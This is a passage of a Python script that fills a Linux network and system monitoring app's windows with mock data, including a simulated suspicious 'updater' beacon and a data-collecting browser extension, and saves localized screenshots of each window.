    y = AlarmWindow(w, 3)
    y._tick.stop()
    y.resize(1080, 470)
    y.rules.refresh()
    y.rules.table.selectRow(2)
    qt.processEvents()
    grab(y).save(str(OUT / f"rules{end}.png"))
    y.close()
    I, O, G, M = harden.Item, harden.OPEN, harden.GOOD, harden.OURS
    found = [I("updates", O, 3, "", "sudo dnf install dnf5-plugin-automatic && sudo systemctl enable --now dnf5-automatic.timer"), I("k_trace", O, 2, "kernel.yama.ptrace_scope=0", how="root"), I("k_routes", O, 2, "net.ipv4.conf.all.accept_redirects=1, net.ipv4.conf.all.send_redirects=1", how="root"),
             I("k_secrets", M, 2, "", how="root"), I("k_files", M, 2, "", how="root"), I("keys", G, 3, "", how="own"), I("home", G, 2, "700", how="own")]
    harden.look = lambda before: found
    s = SafetyWindow(w, 4)
    s._tick.stop()
    s.turn()
    for _ in range(200):
        qt.processEvents()
        if not s.harden.busy:
            break
        time.sleep(0.02)
    s.resize(1000, 720)
    s.ensurePolished()
    qt.processEvents()
    grab(s).save(str(OUT / f"hardening{end}.png"))
    s.close()


def panel(lang: str) -> A.Panel:
    tmp = Path(tempfile.mkdtemp())
    cfg = QSettings(str(tmp / "x.ini"), QSettings.Format.IniFormat)
    cfg.setValue("language", lang)
    w = A.Panel(cfg, tmp)
    w._sampler.stop()
    w._frames.stop()
    w.os_text = "Fedora Linux 43 · 6.17.8"
    w.usage.add(1_840_000_000, 210_000_000)
    home, vpn = "M-net Telekommunikations GmbH", "31173 Services AB"
    for days, ip, geo, on in ((3, "198.51.100.23", Geo("DE", "Munich", home), False),
                              (2, "203.0.113.90", Geo("SE", "Malmö", vpn), True),
                              (1, "198.51.100.61", Geo("DE", "Munich", home), False)):
        w.history.record(ip, geo, on, NOW - timedelta(days=days, minutes=47 * days))
    for days, down, up, ping, load, isp, on in ((3, 94.1, 38.7, 9, 31, home, False),
                                                (2, 81.6, 35.2, 28, 52, vpn, True),
                                                (1, 95.3, 39.0, 9, 29, home, False),
                                                (0, 87.4, 36.9, 18, 41, vpn, True)):
        w.speeds.record({"down": down, "up": up, "ping": ping, "loaded": load, "auto": days < 3}, isp, on,
                        NOW - timedelta(days=days, minutes=13 * days))
    for k in range(A.POINTS + 2):
        s = max(0, math.sin(k / 5) + .6 * math.sin(k / 2.3))
        w.add_sample(s * 6e6 + 3e4, abs(math.sin(k / 7 + 1)) ** 3 * 1.4e6 + 8e3)
    w.peak = max(w.down)
    w.report = w.assess_last()
    w.set_nic("wg0-mullvad", True, "192.168.178.24")
    w.set_wifi("Home 5G")
    w.set_dns(["10.64.0.1"])
    w.set_ip("203.0.113.47", Geo("DE", "Frankfurt am Main", vpn))
    w.resolver, w.ping = Geo("DE", "", vpn), (18, 0)
    return w


A.block.supported = lambda: True
A.block.read_options = lambda: {"view": 1000, "kill": ["wg0"], "apps": [{"path": "/home/anna/.cache/updater", "until": None}], "cpu": None, "charge": 80, "off": ["ModemManager.service"], "net": {"wifi": "on"}, "hard": {}, "image": {"every": "weekly", "home": True, "user": 1000}, "snap": True,
                                "auto": {"battery": 60, "plugged": 100, "hot": 60}}
A.block.cpu_now = lambda: 60
A.block.charge_now = lambda: 80
A.diskhealth.drives = lambda: [A.diskhealth.Drive("Samsung SSD 970 EVO Plus 500GB", 500107862016, "nvme", "good", 41, 6120, 14, 100, 0),
                               A.diskhealth.Drive("WDC WD10SPZX", 1000204886016, "hdd", "wear", 34, 21400, None, None, 8)]
A.boot.look = lambda: {"times": {"firmware": 5.9, "loader": 2.1, "kernel": 1.3, "initrd": 4.2, "userspace": 14.6, "total": 28.1},
                       "units": {"NetworkManager-wait-online.service": True, "ModemManager.service": False, "cups.service": True, "docker.service": True},
                       "blame": [("NetworkManager-wait-online.service", 6.8), ("docker.service", 3.4), ("plymouth-quit-wait.service", 2.9), ("firewalld.service", 0.9),
                                 ("dev-nvme0n1p3.device", 0.8), ("cups.service", 0.2)]}
A.boot.programs = lambda: [{"id": "a", "name": "Telegram", "does": "/usr/bin/telegram-desktop -autostart", "on": True},
                           {"id": "b", "name": "Steam", "does": "/usr/bin/steam -silent", "on": False}]
A.block.cpu_files = lambda: (Path("max_perf_pct"), [])
A.cpulimit.top_ghz = lambda: 4.9
for lang in LANGUAGES:
    end = "" if lang == "en" else f".{lang}"
    w = panel(lang)
    shots = [grab(w)]
    w.toggle_details(True)
    w.names.site = lambda ip: SITES.get(ip, ("", ""))[0]
    w.names.sites.refresh = lambda *a: None
    w.names.domains = lambda ip: ["chatgpt.com"] if ip == "203.0.113.35" else []
    w.countries.load()
    w.countries.code = lambda ip: {"203.0.113.10": "DE", "203.0.113.21": "US", "203.0.113.35": "US", "203.0.113.52": "IE",
                                   "203.0.113.60": "PA", "203.0.113.80": "US", "203.0.113.77": "CZ", "198.51.100.77": "DE", "198.51.100.23": "NL"}.get(ip, "")
    w.names.owner = lambda ip: "Cloudflare" if ip == "203.0.113.35" else SITES.get(ip, ("", ""))[0]
    w.rate = lambda f: RISK.get(f.ip, (1, []))
    own_site = w.names.site
    w.names.site = lambda ip: "31173 Services AB" if ip == "198.51.100.77" else own_site(ip)
    w.names.host = lambda ip: SITES.get(ip, ("", ""))[1]
    w.cpu_name = "i7-10510U"
    w.system = machine(60)
    w.flows = Snapshot(FLOWS, "198.51.100.77:51820", True, full=True)
    w.health = [Check("disk", 15, "bad"), Check("ports", 10, "mid", "22/tcp sshd", "sudo ss -tulnp"), Check("zone", 5, "mid", "FedoraWorkstation",
                "sudo firewall-cmd --set-default-zone=public"), Check("updates", 15, "good", "3"), Check("firewall", 15, "good", "firewalld"),
                Check("danger", 15, "good"), Check("mac", 10, "good", "SELinux"), Check("kill", 10, "good"), Check("wifi", 10, "good", "WPA3"),
                Check("lock", 10, "good"), Check("preload", 10, "good"), Check("leak", 5, "good"), Check("reboot", 5, "good"),
                Check("login", 5, "good"), Check("loose", 5, "good"), Check("boot", 5, "unknown")]
    shots.append(grab(w))
    numbered(w).save(str(OUT / f"panel{end}.png"))
    from sysnet.featurewindow import FeatureWindow
    for name, words in (("features", ""), ("search", {"": "backup", ".tr": "yedek", ".de": "backup", ".ru": "копия"}[end])):
        all_ = FeatureWindow(w)
        all_.resize(1040, 820 if not words else 330)
        all_.search.setText(words)
        all_.show()
        qt.processEvents()
        all_.search.clearFocus()
        grab(all_).save(str(OUT / f"{name}{end}.png"))
        all_.close()
    menu = w.build_menu(QMenu())
    menu.resize(menu.sizeHint())
    shots.append(grab(menu))
    width = sum(s.width() // 2 + 20 for s in shots)
    height = max(s.height() // 2 for s in shots) + 20
    sheet = QPixmap(2 * width, 2 * height)
    sheet.setDevicePixelRatio(2)
    sheet.fill(Qt.GlobalColor.transparent)
    p, x = QPainter(sheet), 10
    for s in shots:
        p.drawPixmap(x, 10, s)
        x += s.width() // 2 + 20
    p.end()
    sheet.save(str(OUT / f"screenshot{end}.png"))
    w.speeds.record({"down": 2.9, "up": 4.5, "ping": 17, "loaded": 434, "loss": 0, "auto": True,
                     "link": {"kind": "wifi", "ghz": 2.4, "signal": "-58 dBm", "weak": False,
                              "powersave": True}}, "M-net Telekommunikations GmbH", False, NOW)
    w.report = w.assess_last()
    r = A.ReportWindow(w)
    r.resize(620, r.sizeHint().height())
    r.ensurePolished()
    r.layout().activate()
    r.resize(620, max(r.layout().heightForWidth(620), 100))
    qt.processEvents()
    grab(r).save(str(OUT / f"report{end}.png"))
    w.speeds.data.pop()
    w.flows = Snapshot(FLOWS + [NORD], "198.51.100.77:51820", True, beside=BESIDE, full=True)
    f = A.FlowsWindow(w)
    f.resize(1200, 440)
    f.ensurePolished()
    qt.processEvents()
    grab(f).save(str(OUT / f"connections{end}.png"))
    luck, begin, past = random.Random(9), time.time(), []
    for i in range(1, 240):
        past.append(Entry(begin - 60 * i - luck.uniform(0, 3), 0, True, "updater", "TCP", "203.0.113.60", 4444, exe="/home/anna/.cache/updater", down=240, up=1900, brief=i % 4 == 0))
    past.append(Entry(begin - 9 * 3600, begin, False, "nordvpnd", "TCP", "203.0.113.80", 443, exe="/usr/sbin/nordvpnd", unit=NORD.unit, down=96e3, up=81e3,
                      beats=[round(300 * i + luck.uniform(-4, 4)) for i in range(1, 107)]))
    for ip, app, port, n, size in (("203.0.113.10", "firefox", 443, 46, 9e7), ("203.0.113.35", "firefox", 443, 71, 3e6), ("203.0.113.36", "firefox", 443, 28, 1e6),
                                   ("203.0.113.52", "chrome", 443, 19, 2e7), ("203.0.113.21", "git", 22, 12, 7e6), ("203.0.113.77", "dnf", 80, 9, 8e7)):
        for _ in range(n):
            at = begin - luck.uniform(20, 86000)
            past.append(Entry(at, at + luck.expovariate(1 / 200), True, app, "UDP" if app == "chrome" else "TCP", ip, port, exe=f"/usr/bin/{app}",
                              down=luck.expovariate(1 / size), up=luck.expovariate(20 / size)))
    for e in past:
        e.start = max(e.start, begin - 86000)
        e.stop = max(e.stop, e.start + (0 if e.brief else 2))
    w.flow_log._new = sorted(past, key=lambda e: e.start)
    w.flow_log.save()
    w.flow_log.name({ip: site for ip, (site, _) in SITES.items() if site})
    w.programs.data["seen"] = {n: {"name": n, "exe": x, "package": k, "first": 1, "last": 1} for n, x, k in (
        ("updater", "/home/anna/.cache/updater", ""), ("nordvpnd", "/usr/sbin/nordvpnd", "nordvpn"))}
    f.resize(1100, 540)
    for page, name in ((1, "past"), (2, "top"), (3, "beacons")):
        f.tabs.setCurrentIndex(page)
        f.ensurePolished()
        qt.processEvents()
        f.past.fill()
        end_of_wait = time.time() + 20
        while f.past.busy and time.time() < end_of_wait:                            # it reads on a thread of its own
            qt.processEvents()
            time.sleep(0.01)
        qt.processEvents()
        qt.processEvents()
        grab(f).save(str(OUT / f"{name}{end}.png"))
    f.past.stop()
    f.resize(1100, 460)
    f.doors.ask = lambda work: None
    f.tabs.setCurrentWidget(f.doors)
    d = doors.Door
    f.doors.show_result(([d("TCP", 6379, "redis-server", 2301, "redis", unit="/system.slice/redis.service", addresses=["0.0.0.0"], reach="network"),
                          d("TCP", 22, "sshd", 1201, "root", unit="/system.slice/sshd.service", addresses=["0.0.0.0", "::"], reach="network"),
                          d("TCP", 1716, "kdeconnectd", 3120, "anna", addresses=["*"], reach="network"), d("UDP", 5353, "avahi-daemon", 940, "avahi", unit="/system.slice/avahi-daemon.service",
                            addresses=["0.0.0.0", "::"], reach="network"), d("TCP", 631, "cupsd", 1102, "root", unit="/system.slice/cups.service", addresses=["127.0.0.1", "::1"]),
                          d("TCP", 445, "smbd", 1410, "root", "/usr/sbin/smbd", "/system.slice/smb.service", ["0.0.0.0", "::"], "network", True),
                          d("TCP", 8080, "python3", 6220, "anna", addresses=["127.0.0.1"])], 7))
    f.doors.table.setCurrentCell(0, 0)
    qt.processEvents()
    grab(f).save(str(OUT / f"ports{end}.png"))
    facts = {"app": "nordvpnd", "exe": "/usr/sbin/nordvpnd", "service": "nordvpnd.service", "description": "NordVPN Daemon", "user": "root",
             "package": "nordvpn", "version": "6.0.1", "maker": "NordVPN", "started": NOW.timestamp() - 9000, "parent": "systemd"}
    m = SystemWindow(w)
    for i in range(61):
        m.view.show_look(machine(i))
    m.show_look(machine(61, PROCS))
    begin_live = time.monotonic()
    m.live_page.rates = lambda: (w.down[-1 - int(step) % 60] if step < 61 else 5.9e6, w.up[-1 - int(step) % 60] if step < 61 else 1.1e6)
    for step in range(62):
        m.live_page.show_look(machine(step, PROCS if step > 58 else None), begin_live - 61 + step)
    m.table.selectRow(2)
    m.resize(1060, 700)
    m.ensurePolished()
    qt.processEvents()
    grab(m).save(str(OUT / f"system{end}.png"))
    m.tabs.setCurrentWidget(m.live_page)
    m.resize(1060, 860)
    m.ensurePolished()
    qt.processEvents()
    grab(m).save(str(OUT / f"live{end}.png"))
    m.tabs.setCurrentWidget(m.file_page)
    m.file_page.input.setText("/run/media/anna/USB")
    m.file_page.show_result(holders.Answer([holders.Holder(Process(5120, "evince", "anna", mine=True), "/run/media/anna/USB/thesis.pdf", {"open"}),
                                            holders.Holder(Process(5307, "libreoffice", "anna", mine=True), "/run/media/anna/USB/budget.ods", {"writes"}),
                                            holders.Holder(Process(5444, "bash", "anna", mine=True), "/run/media/anna/USB", {"inside"})], 212))
    m.resize(1060, 700)
    m.ensurePolished()
    qt.processEvents()
    grab(m).save(str(OUT / f"files{end}.png"))
    clock = [time.time() - 7 * 86400]
    for log in w.records:
        log._clock = lambda: clock[0]
    lucky = random.Random(4)
    while clock[0] < time.time() - 60:
        clock[0] += 30
        hour = datetime.fromtimestamp(clock[0]).hour
        if 8 <= hour < 24:                                  # the laptop sleeps at night
            w.heat_log.add(58 + 6 * math.sin(clock[0] / 9000) + 19 * (hour in (15, 20, 21)) * abs(math.sin(clock[0] / 2100)) + lucky.uniform(-4, 5))
            w.load_log.add(min(100, max(1, 11 + 8 * math.sin(clock[0] / 9000) + 70 * (hour in (15, 20, 21)) * abs(math.sin(clock[0] / 2100)) + lucky.expovariate(1 / 7))))
            peak = (hour in (15, 20, 21)) * abs(math.sin(clock[0] / 2100))
            w.memory_log.add(min(97, 46 + 9 * math.sin(clock[0] / 12000) + 34 * peak + lucky.uniform(-2, 2)))
            w.fan_log.add(max(0, 2150 + 500 * math.sin(clock[0] / 9000) + 2900 * peak + lucky.uniform(-150, 150)) if hour > 9 else 0)
            w.program_log.add([Process(1, "blender", "anna", 70 * peak, 1.2e9 + 3.4e9 * peak), Process(2, "firefox", "anna", 5 + lucky.expovariate(1 / 4), 2.6e9),
                               Process(3, "gnome-shell", "anna", 2.2, 4.1e8), Process(4, "code", "anna", 1.7, 9.5e8), Process(5, "dnf5", "root", 6 * (hour == 11), 2.1e8),
                               Process(6, "pipewire", "anna", 0.5, 4e7), Process(7, "updater", "anna", 0.9, 9e7)])
    m.tabs.setCurrentIndex(2)
    m.report.period.setCurrentIndex(1)
    m.report.fill()
    m.resize(1060, 860)
    qt.processEvents()
    grab(m).save(str(OUT / f"heat{end}.png"))
    today = A.datetime.now().toordinal()
    w.disk_log.data = {"/": [[today - 29 + i, int(2.04e11 + 1.3e9 * i), int(2.91e11 + 1.3e9 * (29 - i))] for i in range(30)]}
    w.boot_log.data = [{"id": str(i), "at": 1.0 * i, "total": t} for i, t in enumerate((31.2, 29.8, 30.4, 28.1))]
    w.boot_log.add = lambda *_: None
    for page, name in ((3, "cpu"), (4, "memory"), (5, "fan"), (6, "limit"), (7, "disks"), (8, "start")):
        m.tabs.setCurrentIndex(page)
        if name == "fan":                                       # a point in the evening was clicked
            m.fan_report.pick(max(m.fan_report.chart.parts, key=lambda q: q.mean))
        for _ in range(60):
            qt.processEvents()
            time.sleep(0.003)
        grab(m).save(str(OUT / f"{name}{end}.png"))
    watch_pictures(w, end)
    w.identifier.ask = lambda flow: facts
    d = DetailsWindow(w, NORD)
    d.resize(640, 400)
    d.ensurePolished()
    qt.processEvents()
    grab(d).save(str(OUT / f"details{end}.png"))
    w.devices.add([Device("a8:00:00:00:00:01", "192.168.178.1", kind="router")], NOW.timestamp() - 9e6)
    w.devices_now = [Device("a8:00:00:00:00:01", "192.168.178.1", "fritz", "AVM GmbH", "router", False, "FRITZ!OS", True),
                     Device("a8:00:00:00:00:20", "192.168.178.20", "DESKTOP-4KQ81RD", "ASUSTek Computer Inc.", "", False, "Windows", True),
                     Device("d2:00:00:00:00:21", "192.168.178.21", "Annas-iPhone", "", "", True, "iOS", False),
                     Device("a8:00:00:00:00:24", "192.168.178.24", "fedora", "Intel Corporate", "self", False, w.os_text, True),
                     Device("a8:00:00:00:00:30", "192.168.178.30", "", "Hewlett Packard", "", False, "os_printer", True),
                     Device("a8:00:00:00:00:33", "192.168.178.33", "LGwebOSTV", "LG Electronics", "", False, "webOS", True)]
    w.lan_area = lambda: "192.168.178.0/24"
    w.devices.add(w.devices_now[:5], NOW.timestamp() - 8e6)
    w.devices.add(w.devices_now, NOW.timestamp())
    for d in w.devices_now[1:5]:
        w.devices.trust("a8:00:00:00:00:01", d.mac)
    w.guards = lambda: [("protection", "good", A.T["gd_on"] + " (ClamAV)"), ("respond", "off", A.T["gd_off"]), ("virustotal", "good", A.T["gd_nodocs"]), ("backup", "good", A.T["gd_good"] + ", 02.01. 08:35")]
    s = SafetyWindow(w)
    s._tick.stop()
    s.resize(940, 700)
    s.table.selectRow(2)
    s.ensurePolished()
    qt.processEvents()
    grab(s).save(str(OUT / f"security{end}.png"))
    w.traffic_log.report = lambda days=1, by="site", *a: [(n, traffic.Row(v, 0)) for n, v in (
        ("firefox", 4.4e9), ("dnf", 7.4e8), ("chrome", 4.1e8), ("git", 7.2e8), ("updater", 1e7), ("nordvpnd", 1.8e6))]
    day = NOW.timestamp()
    w.programs.data["seen"] = {n: {"name": n, "exe": x, "package": k, "first": day - f * 86400, "last": day - l * 60} for n, x, k, f, l in (
        ("updater", "/home/anna/.cache/updater", "", 0.02, 1), ("chrome", "/opt/google/chrome/chrome", "google-chrome-stable", 9, 3),
        ("git", "/usr/libexec/git-core/git-remote-https", "git-core", 41, 70), ("dnf", "/usr/bin/dnf5", "dnf5", 63, 190),
        ("nordvpnd", "/usr/sbin/nordvpnd", "nordvpn", 63.1, 0), ("firefox", "/usr/lib64/firefox/firefox", "firefox", 63.2, 0))}
    w.programs.data["since"] = 0
    s.tabs.setCurrentIndex(1)
    s.resize(1100, 400)
    s.fill_programs()
    qt.processEvents()
    s.shown = []
    s.fill_programs()
    qt.processEvents()
    grab(s).save(str(OUT / f"programs{end}.png"))
    del w.traffic_log.report
    s.tabs.setCurrentIndex(2)
    s.resize(1100, 440)
    qt.processEvents()
    s.fill_devices()
    qt.processEvents()
    grab(s).save(str(OUT / f"network{end}.png"))
    h = A.HistoryWindow(w.history, w.speeds)
    h.tabs.setCurrentIndex(1)
    h.resize(840, 330)
    h.ensurePolished()
    qt.processEvents()
    grab(h).save(str(OUT / f"history{end}.png"))

    A.block.read_blocks = lambda: [
        {"kind": "site", "target": "example.com", "until": time.time() + 2 * 3600 + 1500},
        {"kind": "ip", "target": "198.51.100.23", "until": time.time() + 6 * 86400},
        {"kind": "ip", "target": "203.0.113.0/24", "until": None}]
    w.reasons.data = {"203.0.113.0/24": PAST[lang][1]}
    b = A.BlockWindow(w)
    b.resize(860, 370)
    b.table.selectRow(1)
    b.period.setCurrentIndex(len(A.BLOCK_FOR) - 1)
    b.ensurePolished()
    qt.processEvents()
    grab(b).save(str(OUT / f"block{end}.png"))
    dice = random.Random(7)
    w.speeds.data = []
    for i in range(56, 0, -1):
        at = NOW - timedelta(hours=3 * i)
        busy, vpn = 0.55 if 18 <= at.hour < 24 else 1, i % 5 < 2
        w.speeds.data.append({"time": at.isoformat(), "down": (92 - 14 * vpn) * busy + dice.uniform(-6, 3),
                              "up": 38 - 4 * vpn + dice.uniform(-3, 1), "ping": 9 + 14 * vpn + dice.randint(0, 6),
                              "loaded": 30 + 14 * vpn + dice.randint(0, 25), "isp": "M-net", "vpn": vpn, "auto": True})
    h = A.HistoryWindow(w.history, w.speeds, 100)
    h.resize(840, 620)
    h.ensurePolished()
    qt.processEvents()
    grab(h).save(str(OUT / f"speeds{end}.png"))
    changed = w.speeds.data[-2]["time"]
    w.boosts.data["changed"], w.boosts.before["energy"] = (A.datetime.fromisoformat(changed) - timedelta(hours=1)).isoformat(), "power-saver"
    last = A.datetime.fromisoformat(changed)
    kept = w.speeds.data
    w.speeds.data = [{"time": (last + timedelta(hours=3 * i)).isoformat(), "down": d, "up": u, "ping": 17, "loaded": 40, "vpn": True, "isp": "", "link": {"kind": "wifi"}}
                     for i, d, u in ((-5, 61.3, 33.8), (-4, 58.9, 34.5), (-3, 63.0, 34.1), (0, 84.2, 35.6), (1, 87.4, 36.9))]
    boost.look = lambda before: boost.Look([boost.Item(*i) for i in (("wifi", "on"), ("band", "off", True), ("nord", "fine"), ("energy", "on"), ("buffers", "off", True),
                                                                           ("bbr", "off"), ("mtu", "off"))], {"kind": "wifi", "ghz": 2.4})
    b = BoostWindow(w)
    for _ in range(40):
        qt.processEvents()
        time.sleep(0.003)
    b.page.choose()
    b.resize(760, 900)
    b.ensurePolished()
    qt.processEvents()
    grab(b).save(str(OUT / f"boost{end}.png"))
    w.speeds.data = kept
    summary, title, why, fix, verify, notes = AI[lang]
    w.cfg.setValue("ai_key_claude", True)
    w.cfg.setValue("ai_more", True)
    w.cfg.setValue("ai_on", True)
    apps = ("updater", "203.0.113.60 · PA", "suspicious"), ("firefox", "Netflix · DE, chatgpt.com · US", "normal"), \
        ("git", "GitHub · US", "normal"), ("dnf", "Fedora · CZ", "normal")
    grade_why, attack, better = GRADE[lang]
    w.reports.add({"summary": summary, "grade": 47, "grade_why": grade_why, "attack": {"verdict": "likely", "text": attack},
        "improvements": [{"title": t, "why": y, "area": r, "how": how} for t, y, r, how in better], "problems": [{
        "id": "x", "title": title, "severity": 8, "confidence": "medium", "why": why, "fix": fix, "verify": verify,
        "technique": "T1571 Non-Standard Port", "evidence": "updater → 203.0.113.60:4444, risk 9/10, 5 blacklists; "
        "~/.cache/updater, no package; 38 × 60 s"}],
        "reviewed": [{"app": x, "destination": d, "verdict": v, "note": n} for (x, d, v), n in zip(apps, notes)],
        "history": PAST[lang][0], "actions": [
            {"kind": "block", "target": "203.0.113.60", "hours": 0, "confidence": "high", "risk": 9, "done": "", "reason": PAST[lang][1]},
            {"kind": "wifi_powersave_off", "target": "", "hours": 0, "confidence": "medium", "risk": 0, "done": "",
             "reason": PAST[lang][2]}],
        "tokens": [41_840, 5_312]}, "claude", "claude-haiku-5-5", NOW)
    a = AiWindow(w)
    a.resize(960, 1180)
    a.ensurePolished()
    qt.processEvents()
    grab(a).save(str(OUT / f"ai{end}.png"))
    guard_pictures(w, end)
    protection_shots(w, end)
    backup_shots(w, end)
    log = w.traffic_log
    for ip, app, d, u in (("203.0.113.10", "firefox", 4.2e9, 31e6), ("203.0.113.35", "firefox", 212e6, 48e6),
                          ("203.0.113.21", "git", 86e6, 640e6), ("203.0.113.52", "chrome", 390e6, 22e6),
                          ("203.0.113.77", "dnf", 740e6, 5e6), ("203.0.113.60", "updater", 0.4e6, 9.6e6),
                          ("203.0.113.36", "firefox", 31e6, 3e6), ("udp", "chrome", 1.6e9, 41e6)):
        log._book(ip, app, d, u)
    for ip, (site, _) in SITES.items():
        log.name(ip, site)
    log.name("203.0.113.36", "chatgpt.com")
    log.save()
    t = A.TrafficWindow(w)
    t.resize(1000, 480)
    t.ensurePolished()
    qt.processEvents()
    grab(t).save(str(OUT / f"traffic{end}.png"))
    y = WeekWindow(w)
    y.resize(820, 700)
    y.ensurePolished()
    QApplication.processEvents()
    grab(y).save(str(OUT / f"week{end}.png"))
    ext = "abcdefghijklmnopabcdefghijklmnop"

    def host(requests, down, up, ip, quic=False, plain=False, pages=(), extensions=()):
        return {"requests": requests, "down": down, "up": up, "quic": quic, "plain": plain, "ips": [ip], "pages": list(pages),
                "errors": {}, "extensions": list(extensions)}
    at = int(NOW.timestamp() * 1000)
    w.lists.score = lambda ip, *a: RISK.get(ip, (1, []))
    w.set_browser_log({
        "browser": "Brave 1.93", "start": at - 180_000, "end": at, "requests": 214, "secure_dns": "secure",
        "secure_dns_in_use": True, "extensions": {ext: "Coupon Helper"}, "hosts": {
            "www.youtube.com": host(48, 61.2e6, 1.4e6, "203.0.113.52", True),
            "chatgpt.com": host(36, 2.1e6, 380e3, "203.0.113.35", True),
            "github.com": host(22, 940e3, 51e3, "203.0.113.21"),
            "collect.coupon.example": host(9, 12e3, 1.9e6, "203.0.113.60", pages=["github.com", "chatgpt.com"], extensions=[ext]),
            "ads.example.net": host(31, 720e3, 44e3, "203.0.113.10", pages=["news.example.org", "www.youtube.com", "shop.example"]),
            "old.example.org": host(3, 88e3, 2e3, "203.0.113.77", plain=True)}})
    n = BrowserWindow(w)
    n._tick.stop()
    if not n.browser.count():
        n.browser.addItem("Brave")
    n.browser.setItemText(0, "Brave")
    for widget in (n.browser, n.minutes, n.start):
        widget.show()
    n.resize(1160, 560)
    n.ensurePolished()
    qt.processEvents()
    grab(n).save(str(OUT / f"browser{end}.png"))
